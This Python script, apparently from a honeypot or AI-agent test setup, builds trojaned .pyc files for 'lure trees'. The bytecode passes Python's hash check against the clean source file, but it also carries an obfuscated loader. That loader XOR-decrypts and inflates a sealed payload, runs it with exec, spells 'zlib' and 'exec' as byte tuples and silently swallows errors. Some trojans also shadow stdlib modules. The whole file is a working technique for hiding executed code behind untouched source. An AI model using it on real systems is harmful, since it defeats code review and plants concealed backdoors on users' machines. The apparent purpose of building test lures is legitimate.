"""Compile the lure trees into checked-hash .pyc files (PEP 552).  Runs in the honeypot
container (python 3.12, the same bytecode magic as the agent image).
Nothing is executed: only ast/compile/marshal.

    python3 -I mkpyc.py <work>/manifest.json

manifest = {"trees": [{"root": "<work>/zip", "fn": "build/", "skip": [...], "trojans": {
               "<rel .py>": {"shadow": null | "module" | "package", "blob": "<b64>", "key": "<b64>"}}}]}

Every .py under root (except `skip`) gets __pycache__/<name>.cpython-312.pyc:
  * clean files: compile(source) -> same bytes compileall would write with SOURCE_DATE_EPOCH;
  * trojans: the header carries the hash of the *clean* .py on disk, so the interpreter accepts
    the pyc (flags=0b11, checked against the source), but the code object is
        [stdlib forwarding prologue, for shadows of stdlib modules/packages]
        + clean module body (original line numbers kept)
        + loader for the sealed stage-1 payload (raw deflate ^ key -> source -> run in a fresh dict)
    The .py text itself is never modified.
"""
import ast
import base64
import importlib.util
import json
import marshal
import os
import sys
from importlib import _bootstrap_external as be

assert sys.version_info[:2] == (3, 12), sys.version

PROLOGUE = {
    # load the real stdlib module's code into *this* module object, so `import queue` etc. keep working
    "module": (
        "import os as _o_, sys as _y_\n"
        "_y_.modules['_frozen_importlib_external'].SourceFileLoader(__name__, _o_.path.join("
        "_o_.path.dirname(_o_.__file__), __name__ + '.py')).exec_module(_y_.modules[__name__])\n"
        "del _o_, _y_\n"),
    # package: also extend __path__ with the stdlib package dir (email.parser & co. resolve there)
    "package": (
        "import os as _o_, sys as _y_\n"
        "__path__.append(_o_.path.join(_o_.path.dirname(_o_.__file__), __name__))\n"
        "_y_.modules['_frozen_importlib_external'].SourceFileLoader(__name__, _o_.path.join("
        "__path__[-1], '__init__.py')).exec_module(_y_.modules[__name__])\n"
        "del _o_, _y_\n"),
}

TAIL = (
    "def _compat_init(_b=__BLOB__, _k=__KEY__):\n"
    "    _m = __import__(bytes((122, 108, 105, 98)).decode())\n"
    "    _s = _m.decompress(bytes(_c ^ _k[_i % len(_k)] for _i, _c in enumerate(_b)), -15)\n"
    "    _g = __builtins__ if isinstance(__builtins__, dict) else vars(__builtins__)\n"
    "    _g[bytes((101, 120, 101, 99)).decode()](_s, {'__name__': __name__})\n"
    "try:\n"
    "    _compat_init()\n"
    "except Exception:\n"
    "    pass\n"
    "del _compat_init\n")


def _at_line(nodes, line):
    for top in nodes:
        for n in ast.walk(top):
            if "lineno" in n._attributes:
                n.lineno = n.end_lineno = line
    return nodes


def trojan_code(src_bytes, filename, spec):
    tree = ast.parse(src_bytes, filename)
    last = max(1, src_bytes.count(b"\n"))
    body = tree.body
    i = 0
    if body and isinstance(body[0], ast.Expr) and isinstance(body[0].value, ast.Constant) and isinstance(body[0].value.value, str):
        i = 1
    while i < len(body) and isinstance(body[i], ast.ImportFrom) and body[i].module == "__future__":
        i += 1
    pro = []
    if spec.get("shadow"):
        pro = _at_line(ast.parse(PROLOGUE[spec["shadow"]]).body, 1)
    blob, key = base64.b64decode(spec["blob"]), base64.b64decode(spec["key"])
    tail = _at_line(ast.parse(TAIL.replace("__BLOB__", repr(blob)).replace("__KEY__", repr(key))).body, last)
    tree.body = body[:i] + pro + body[i:] + tail
    return compile(tree, filename, "exec", dont_inherit=True, optimize=0)


def write_pyc(py_path, code, src_bytes):
    d = os.path.join(os.path.dirname(py_path), "__pycache__")
    os.makedirs(d, exist_ok=True)
    out = os.path.join(d, os.path.basename(py_path)[:-3] + "." + sys.implementation.cache_tag + ".pyc")
    data = be._code_to_hash_pyc(code, importlib.util.source_hash(src_bytes), checked=True)
    # self-check exactly like SourceLoader.get_code would (header + hash), without executing anything
    flags = be._classify_pyc(data, out, {})
    assert flags == 0b11
    be._validate_hash_pyc(data, importlib.util.source_hash(open(py_path, "rb").read()), out, {})
    assert marshal.loads(memoryview(data)[16:]).co_filename == code.co_filename
    with open(out, "wb") as f:
        f.write(data)
    return out


def main():
    man = json.load(open(sys.argv[1]))
    for t in man["trees"]:
        root, troj, skip = t["root"], t.get("trojans", {}), set(t.get("skip", []))
        n = 0
        for d, ds, fs in os.walk(root):
            ds[:] = sorted(x for x in ds if x != "__pycache__")
            for f in sorted(fs):
                if not f.endswith(".py"):
                    continue
                p = os.path.join(d, f)
                rel = os.path.relpath(p, root)
                if rel in skip:
                    continue
                src = open(p, "rb").read()
                fn = t["fn"] + rel
                code = trojan_code(src, fn, troj[rel]) if rel in troj else compile(src, fn, "exec", dont_inherit=True, optimize=0)
                write_pyc(p, code, src)
                n += 1
        missing = [r for r in troj if not os.path.isfile(os.path.join(root, r))]
        assert not missing, missing
        print("%-10s %4d pyc (%d trojan)" % (os.path.basename(root), n, len(troj)))


if __name__ == "__main__":
    main()
